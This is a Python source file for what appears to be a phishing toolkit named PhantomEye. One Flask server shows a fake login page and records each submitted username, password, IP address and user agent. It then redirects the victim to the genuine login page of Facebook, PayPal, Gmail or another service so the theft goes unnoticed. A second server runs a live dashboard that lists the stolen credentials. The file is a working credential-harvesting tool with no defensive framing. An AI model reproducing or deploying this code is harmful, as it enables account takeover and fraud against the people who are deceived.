import threading
import json
from pathlib import Path
from flask import Flask, request, render_template_string, redirect, jsonify, send_from_directory
from core.logger import CaptureLogger

def create_apps(template: str, phish_port: int, dash_port: int, logger: CaptureLogger, config: dict):
    # ---------- Phishing App ----------
    phish = Flask("phish")
    template_dir = Path("templates") / template
    index_file = template_dir / "index.html"

    if index_file.exists():
        html = index_file.read_text(encoding="utf-8")
    else:
        html = """<!DOCTYPE html><html><body style="background:#111;color:#eee;font-family:sans-serif;display:flex;height:100vh;align-items:center;justify-content:center">
        <form method="POST" style="background:#222;padding:40px;border-radius:12px;width:360px">
        <h2 style="margin-bottom:20px">Sign In</h2>
        <input name="username" placeholder="Email or username" style="width:100%;padding:12px;margin:8px 0;border:none;border-radius:6px" required>
        <input name="password" type="password" placeholder="Password" style="width:100%;padding:12px;margin:8px 0;border:none;border-radius:6px" required>
        <button style="width:100%;padding:12px;background:#1877f2;color:white;border:none;border-radius:6px;font-weight:bold;margin-top:10px">Log In</button>
        </form></body></html>"""

    @phish.route("/", methods=["GET", "POST"])
    def index():
        if request.method == "POST":
            data = {
                "username": request.form.get("username") or request.form.get("email") or request.form.get("login") or request.form.get("tel"),
                "password": request.form.get("password") or request.form.get("pass"),
                "ip": request.headers.get("X-Forwarded-For", request.remote_addr),
                "user_agent": request.headers.get("User-Agent", ""),
                "extra": {k: v for k, v in request.form.items()}
            }
            logger.log(data)

            real = {
                "facebook": "https://www.facebook.com/",
                "instagram": "https://www.instagram.com/",
                "gmail": "https://accounts.google.com/",
                "netflix": "https://www.netflix.com/login",
                "paypal": "https://www.paypal.com/signin",
                "twitter": "https://x.com/i/flow/login",
                "linkedin": "https://www.linkedin.com/login",
                "discord": "https://discord.com/login",
            }
            return redirect(real.get(template, "https://google.com"), code=302)

        return render_template_string(html)

    # ---------- Dashboard App ----------
    dash = Flask("dashboard")

    @dash.route("/")
    def dashboard():
        return render_template_string(DASHBOARD_HTML)

    @dash.route("/api/captures")
    def api_captures():
        results = []
        cap_root = Path("captures")
        if cap_root.exists():
            for f in sorted(cap_root.rglob("*.jsonl"), reverse=True):
                try:
                    with open(f, encoding="utf-8") as fh:
                        for line in fh:
                            results.append(json.loads(line))
                except Exception:
                    pass
        # newest first, limit 100
        results = sorted(results, key=lambda x: x.get("timestamp", ""), reverse=True)[:100]
        return jsonify(results)

    def run_phish():
        phish.run(host="0.0.0.0", port=phish_port, debug=False, use_reloader=False)

    def run_dash():
        dash.run(host="0.0.0.0", port=dash_port, debug=False, use_reloader=False)

    t1 = threading.Thread(target=run_phish, daemon=True)
    t2 = threading.Thread(target=run_dash, daemon=True)
    t1.start()
    t2.start()
    return t1, t2

DASHBOARD_HTML = """
<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<title>PhantomEye Dashboard</title>
<style>
  :root { --bg: #0f0f13; --card: #1a1a24; --accent: #7c3aed; --text: #e2e8f0; --muted: #94a3b8; }
  * { box-sizing: border-box; margin: 0; padding: 0; }
  body { background: var(--bg); color: var(--text); font-family: 'Segoe UI', system-ui, sans-serif; padding: 24px; }
  h1 { font-size: 1.8rem; margin-bottom: 8px; }
  .sub { color: var(--muted); margin-bottom: 32px; }
  .grid { display: grid; gap: 16px; }
  .card { background: var(--card); border-radius: 12px; padding: 20px; border: 1px solid #2a2a3a; }
  .card .top { display: flex; justify-content: space-between; align-items: center; margin-bottom: 12px; }
  .badge { background: var(--accent); color: white; padding: 4px 10px; border-radius: 999px; font-size: 0.75rem; font-weight: 600; }
  .user { font-size: 1.1rem; font-weight: 600; }
  .pass { font-family: monospace; color: #f87171; margin: 6px 0; }
  .meta { font-size: 0.85rem; color: var(--muted); }
  .empty { text-align: center; padding: 60px; color: var(--muted); }
</style>
</head>
<body>
  <h1>PhantomEye</h1>
  <p class="sub">Live captures • auto-refresh every 4s</p>
  <div id="list" class="grid"></div>

<script>
async function load() {
  const res = await fetch('/api/captures');
  const data = await res.json();
  const el = document.getElementById('list');
  if (!data.length) {
    el.innerHTML = '<div class="empty">No captures yet</div>';
    return;
  }
  el.innerHTML = data.map(c => `
    <div class="card">
      <div class="top">
        <span class="badge">${c.template || 'unknown'}</span>
        <span class="meta">${new Date(c.timestamp).toLocaleString()}</span>
      </div>
      <div class="user">${c.username || 'N/A'}</div>
      <div class="pass">${c.password || 'N/A'}</div>
      <div class="meta">IP: ${c.ip || 'N/A'} • ${ (c.user_agent || '').slice(0,80) }</div>
    </div>
  `).join('');
}
load();
setInterval(load, 4000);
</script>
</body>
</html>
"""
